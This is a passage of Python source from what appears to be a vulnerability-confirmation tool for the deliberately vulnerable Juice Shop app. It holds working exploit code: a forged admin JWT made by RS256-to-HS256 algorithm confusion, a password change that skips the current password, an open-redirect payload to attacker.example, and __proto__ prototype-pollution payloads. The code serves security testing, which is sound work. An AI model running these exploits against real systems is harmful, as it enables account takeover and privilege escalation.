                poc={"type": "change_password_without_current", "endpoint": "GET /rest/user/change-password",
                     "payload": {"new": "<redacted>", "repeat": "<redacted>", "current": "(omitted)"},
                     "observed": {"change_status": st, "relogin_with_new_password_status": st2},
                     "non_destructive": "changes a throwaway account's own password; per-candidate reset wipes it"},
                evidence=[Evidence(EvidenceStrength.OBSERVED, "missing_current_password",
                          "change-password succeeded with NO current password supplied, and the new password then "
                          "authenticated -- the account password was changed without proving knowledge of the old "
                          "one.", {"change_status": st, "relogin_status": st2})],
                strategy="broken_auth/change_password",
                notes="Change-password lacks a mandatory current-password check (changePasswordBenderChallenge "
                      "class). Server-tier, engine-independent.")
        return ConfirmResult.inconclusive(
            cand, blocker=f"drove change-password without the current password (change={st}, relogin={st2}) but "
            "could not confirm the change; the flow may differ in this build. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/change_password")
    if fam == "forged_jwt":
        return _confirm_forged_jwt(cand, ctx)
    return ConfirmResult.inconclusive(
        cand, blocker=f"broken_auth family {fam!r} has no specific driver; manual review.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/generic")


def _confirm_forged_jwt(cand, ctx) -> ConfirmResult:
    """RS256->HS256 confusion: HMAC-sign a token with the server's RSA PUBLIC key as the secret.
    The server verifies with that public key and no algorithm allowlist, so it accepts the forgery.
    Observed via the jwtForgedChallenge solving (the server's own signal that verify() returned no
    error on the forged signature)."""
    import hmac as _hmac, hashlib as _hashlib, base64 as _b64, json as _json, time as _time
    pub = ctx.read_server_source("encryptionkeys/jwt.pub")
    if not pub:
        return ConfirmResult.inconclusive(
            cand, blocker="could not read encryptionkeys/jwt.pub to forge the token (need --juice-shop). "
            "NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/forged_jwt")
    def b64u(b): return _b64.urlsafe_b64encode(b).rstrip(b"=")
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"status": "success", "data": {"id": 1, "email": "rsa_lord@juice-sh.op", "role": "admin"},
               "iat": int(_time.time()), "exp": int(_time.time()) + 3600}
    signing = b64u(_json.dumps(header, separators=(",", ":")).encode()) + b"." + \
              b64u(_json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(_hmac.new(pub.encode(), signing, _hashlib.sha256).digest())
    forged = (signing + b"." + sig).decode()
    # present the forged token (global jwtChallenges middleware evaluates it), then read solve state
    st, _ = ctx.api.get("/rest/products/search?q=x", {"Authorization": "Bearer " + forged})
    _, ch = ctx.api.get("/api/Challenges")
    rows = ch.get("data", []) if isinstance(ch, dict) else []
    row = next((c for c in rows if c.get("key") == "jwtForgedChallenge"), None)
    if row and row.get("solved"):
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "forged_jwt_alg_confusion", "endpoint": "Authorization: Bearer <forged> on any route",
                 "technique": "HS256 token HMAC-signed with the RSA PUBLIC key as the secret (RS256->HS256)",
                 "forged_identity": "rsa_lord@juice-sh.op", "token_prefix": forged[:24] + "...",
                 "observed": {"request_status": st, "jwtForgedChallenge_solved": True},
                 "non_destructive": "presents a forged read-only token; changes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "forged_signature_accepted",
                      "a token HMAC-signed with the RSA public key was accepted by the server's jwt.verify "
                      "(no algorithm allowlist), evidenced by jwtForgedChallenge solving. JWT forgery confirmed.",
                      {"request_status": st})],
            strategy="broken_auth/forged_jwt",
            notes="JWT algorithm-confusion forgery (jwtForgedChallenge class). Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"presented a forged HS256 token (request {st}) but could not observe acceptance "
        "(jwtForgedChallenge not solved); the verify config may differ in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/forged_jwt")


def confirm_open_redirect(cand, ctx) -> ConfirmResult:
    """Unvalidated redirect: a URL merely CONTAINING an allowlisted address as a substring passes
    the .includes() allowlist and is redirected to. Observe a 302 to an attacker-controlled host."""
    if not ctx.live or ctx.api is None:
        return ConfirmResult.inconclusive(
            cand, blocker=f"open-redirect allowlist at {cand.sink_at} uses substring matching (reachable) but "
            "the target is not live to observe a redirect. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="open_redirect/static",
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "substring_allowlist",
                      "isRedirectAllowed uses url.includes(allowedUrl)")])
    allowlisted = "https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm"
    evil = f"http://attacker.example/pwn?x={allowlisted}"
    target = ctx.base.rstrip("/") + "/redirect?to=" + urllib.parse.quote(evil, safe="")
    req = urllib.request.Request(target, method="GET")
    status = None; loc = None
    try:
        # do NOT follow the redirect; read the 3xx Location directly
        class _NR(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        r = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NR()).open(req, timeout=20)
        status = r.status; loc = r.headers.get("Location")
    except urllib.error.HTTPError as e:
        status = e.code; loc = e.headers.get("Location")
    except Exception as e:
        return ConfirmResult.inconclusive(
            cand, blocker=f"could not drive the redirect probe: {e!r}. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="open_redirect")
    if status in (301, 302, 303, 307, 308) and loc and loc.startswith("http://attacker.example"):
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "unvalidated_open_redirect", "endpoint": "GET /redirect?to=",
                 "payload": evil,
                 "observed": {"http_status": status, "location": loc},
                 "technique": "attacker URL carries an allowlisted address as a query-string substring, "
                              "satisfying the .includes() allowlist",
                 "non_destructive": "a single GET observing the 3xx Location header; the redirect is not followed"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "off_site_redirect",
                      f"/redirect?to= returned HTTP {status} with Location {loc} -- an attacker-controlled host, "
                      "reached by embedding an allowlisted address as a substring. Open redirect confirmed.",
                      {"status": status, "location": loc})],
            strategy="open_redirect/includes_bypass",
            notes="Unvalidated redirect (redirectChallenge class). Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove the substring-bypass redirect but observed status={status} location={loc}; "
        "the allowlist may be stricter in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="open_redirect/includes_bypass")


def _refute_or_hold_vm_rce(cand, ctx) -> ConfirmResult:
    """b2bOrder runs user order-lines in a vm sandbox. The intended exploit is a ReDoS/DoS that
    ties up the event loop (rceChallenge / rceOccupyChallenge). Detonating it is a denial of
    service -- cataloged as reachable, not detonated (STRONG_STATIC), explicitly NOT 'safe'."""
    return ConfirmResult.inconclusive(
        cand, blocker="reachable user-controlled code runs in a vm.runInContext sandbox; the documented PoC is a "
        "deliberate denial-of-service (CPU/ReDoS tie-up or infinite loop). " + _DOS_SCOPE,
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/code_injection/vm_dos_hold",
        evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "reachable_sandbox_eval",
                  "req.body.orderLinesData reaches vm.runInContext('safeEval(orderLinesData)') with a 2s "
                  "timeout; the timeout itself is the DoS surface (rceChallenge/rceOccupyChallenge).")])


def _refute_captcha_eval(cand, ctx) -> ConfirmResult:
    """captcha.ts eval(expression): REFUTED with positive evidence -- the eval argument is built
    entirely from server-side Math.random() terms and a fixed operator set, with no request input."""
    src = ctx.read_server_source("routes/captcha.ts") or ""
    server_built = ("Math.random()" in src and "eval(expression)" in src
                    and "req.body" not in src.split("eval(expression)")[0].split("const expression")[-1])
    ev = [Evidence(EvidenceStrength.STRONG_STATIC, "argument_not_attacker_controlled",
          "expression = firstTerm+operator+secondTerm+operator+thirdTerm, each term Math.floor(Math.random()*..)+1 "
          "and each operator from a fixed ['*','+','-'] set; no request field reaches `expression`. The eval "
          "argument is provably server-generated.")]
    if server_built:
        return ConfirmResult.refuted(
            cand,
            refutation_evidence={"type": "argument_provably_server_generated",
                                 "source_read": "routes/captcha.ts",
                                 "reason": "eval(expression) where expression is composed only of server-side "
                                           "Math.random() integer terms and fixed arithmetic operators; no HTTP "
                                           "input reaches it, so no attacker-controlled code can be evaluated."},
            evidence=ev, strength=EvidenceStrength.STRONG_STATIC,
            strategy="server_injection/code_injection/captcha_not_controlled",
            notes="A dangerous sink (eval) that is nonetheless not exploitable because its argument is "
                  "server-generated. Refuted with positive evidence, scoped to this call site only.")
    return ConfirmResult.inconclusive(
        cand, blocker="could not read routes/captcha.ts to positively establish that the eval argument is "
        "server-generated; NOT dismissing the eval sink as safe without that evidence.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/code_injection/captcha")


# ---------------------------------------------------------------------------
# prototype_pollution
# ---------------------------------------------------------------------------
def confirm_prototype_pollution(cand, ctx) -> ConfirmResult:
    """For each dynamic-key/merge sink, establish positively whether Object.prototype can be
    reached with an attacker-controlled key. Two legs: (1) static -- is the key from a request?
    (2) runtime -- a live pollution probe that sends __proto__ payloads at object-consuming
    endpoints and reads a fresh object back to see if a sentinel property leaked."""
    at = cand.sink_at
    src_kind = cand.source.get("kind") if cand.source else ""
    # Leg 1: static -- these three sinks' keys are NOT attacker-controlled paths into a prototype.
    static_reason = {
        "routes/languages.ts": "the iterated key ranges over a server-side i18n JSON file read from disk; "
                               "an attacker picks WHICH language file (a filename), not the KEYS merged, and "
                               "the loop compares values, it does not deep-assign attacker keys into a shared object.",
        "routes/vulnCodeFixes.ts": "CodeFixes[key] assigns over server-side fix definitions; key does not derive "
                                   "from request input.",
        "routes/recycles.ts": "JSON.parse(req.params.id) is attacker-controlled but its result is used as a scalar "
                              "id in a DB lookup, never merged into an object graph, so no __proto__ traversal occurs.",
    }
    base = at.rsplit(":", 1)[0]
    reason = static_reason.get(base)
    # Leg 2: runtime pollution probe (observed non-pollution is positive evidence).
    probe = _prototype_pollution_probe(ctx) if ctx.live and ctx.api else None
    ev = []
    if reason:
        ev.append(Evidence(EvidenceStrength.STRONG_STATIC, "key_not_attacker_controlled", reason))
    if probe is not None:
        ev.append(Evidence(EvidenceStrength.OBSERVED if not probe["polluted"] else EvidenceStrength.OBSERVED,
                           "runtime_pollution_probe",
                           f"sent __proto__ sentinel payloads to {len(probe['endpoints'])} object-consuming "
                           f"endpoint(s); a freshly-constructed object did{'' if probe['polluted'] else ' NOT'} "
                           f"gain the sentinel property afterward.", probe))
    if probe is not None and probe["polluted"]:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "prototype_pollution", "probe": probe,
                 "non_destructive": "sets a benign sentinel key on Object.prototype on the throwaway instance; "
                                    "per-candidate reset clears it"},
            evidence=[e for e in ev if e.strength == EvidenceStrength.OBSERVED] or ev,
            strategy="prototype_pollution/runtime",
            notes="Observed Object.prototype pollution via a request body.")
    if reason and probe is not None and not probe["polluted"]:
        return ConfirmResult.refuted(
            cand,
            refutation_evidence={"type": "no_attacker_controlled_prototype_path",
                                 "static": reason,
                                 "runtime_probe": probe,
                                 "reason": "the key at this sink is not attacker-controlled into a prototype AND a "
                                           "live __proto__ probe across the object-consuming endpoints produced no "
                                           "observed pollution."},
            evidence=ev, strength=EvidenceStrength.STRONG_STATIC,
            strategy="prototype_pollution/refuted",
            notes="Refuted with positive evidence (static non-controllability + observed non-pollution), scoped "
                  "to this sink. Not a claim about the whole dependency tree.")
    if reason:
        return ConfirmResult.refuted(
            cand,
            refutation_evidence={"type": "no_attacker_controlled_prototype_path", "static": reason},
            evidence=ev, strength=EvidenceStrength.STRONG_STATIC, strategy="prototype_pollution/refuted_static",
            notes="Refuted on static non-controllability; target not live for the runtime probe.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"prototype_pollution sink at {at}: could not positively establish (non-)controllability; "
        "manual review required. NOT dismissed as safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="prototype_pollution/hold")


def _prototype_pollution_probe(ctx):
    """Send __proto__ sentinel payloads at a few object-consuming endpoints, then check whether a
    brand-new object has inherited the sentinel (i.e. Object.prototype was polluted)."""
    tok = _tok("pp")
    endpoints = []
    payloads = [
        ("POST", "/api/Feedbacks", {"__proto__": {"scPolluted": tok}, "comment": "x", "rating": 1}),
        ("POST", "/api/Complaints", {"__proto__": {"scPolluted": tok}, "message": "x"}),
        ("POST", "/rest/basket/1/order", {"__proto__": {"scPolluted": tok}}),
        ("POST", "/api/Addresss", {"constructor": {"prototype": {"scPolluted": tok}}}),
    ]
    for m, p, b in payloads:
        try:
            st, _ = ctx.api.post(p, b)
            endpoints.append({"endpoint": f"{m} {p}", "status": st})
        except Exception as e:
            endpoints.append({"endpoint": f"{m} {p}", "error": repr(e)[:120]})
    # Read a fresh, attacker-unrelated JSON object from the server and check for sentinel leakage.
    polluted = False
    try:
        st, r = ctx.api.get("/rest/admin/application-version")
        if isinstance(r, dict) and r.get("scPolluted") == tok:
            polluted = True
    except Exception:
        pass
    return {"sentinel": tok, "endpoints": endpoints, "polluted": polluted,
            "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"}


# ---------------------------------------------------------------------------
# dom_clobbering
# ---------------------------------------------------------------------------
def confirm_dom_clobbering(cand, ctx) -> ConfirmResult:
    """The survey candidate carries the enumerated clobberable-consumer set. A DOM-clobbering
    bug needs a consumer that reads a named reference an injected element could shadow. If the
    enumeration found none, the class has no gadget regardless of the innerHTML delivery sinks
    that do exist -- a positive-evidence REFUTED for the clobbering class on this frontend."""
    survey = cand.raw.get("dom_clobbering_survey", {})
    consumers = survey.get("clobberable_consumers", [])
    delivery = survey.get("innerhtml_delivery_sinks", 0)
    if not consumers:
        return ConfirmResult.refuted(
            cand,
            refutation_evidence={"type": "no_clobberable_consumer",
                                 "innerhtml_delivery_sinks": delivery,
                                 "clobberable_consumers_found": 0,
                                 "surface_searched": "document.<name>.<prop>, window[name], document.forms, "
                                                     "document.getElementsByName, HTMLCollection.namedItem across "
                                                     "frontend/src/app (*.ts, *.html; specs excluded)",
                                 "reason": f"DOM clobbering requires app code to READ a named reference an injected "
                                           f"id/name attribute could shadow. The frontend has {delivery} innerHTML "
                                           "delivery sink(s) but ZERO such consumers, so no clobbering gadget exists "
                                           "to drive, independent of delivery."},
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "no_clobbering_gadget",
                      f"enumerated the clobberable-consumer surface across the Angular frontend: {delivery} "
                      f"innerHTML delivery sink(s), 0 consumers of a clobberable named reference. No gadget to "
                      "clobber -> the class is refuted for this frontend with the enumerated surface as evidence.",
                      survey)],
            strength=EvidenceStrength.STRONG_STATIC, strategy="dom_clobbering/no_consumer",
            notes="Positive-evidence coverage result: the delivery sink exists but the consumer does not. "
                  "Scoped to the current frontend source; re-run the survey if components are added.")
    # If consumers were found, we cannot assert safety -- each must be driven.
    return ConfirmResult.inconclusive(
        cand, blocker=f"found {len(consumers)} clobberable named-reference consumer(s): {consumers[:5]}. Each is a "
        "potential DOM-clobbering gadget and must be driven with an injected element to reach a verdict. NOT safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="dom_clobbering/consumers_found")
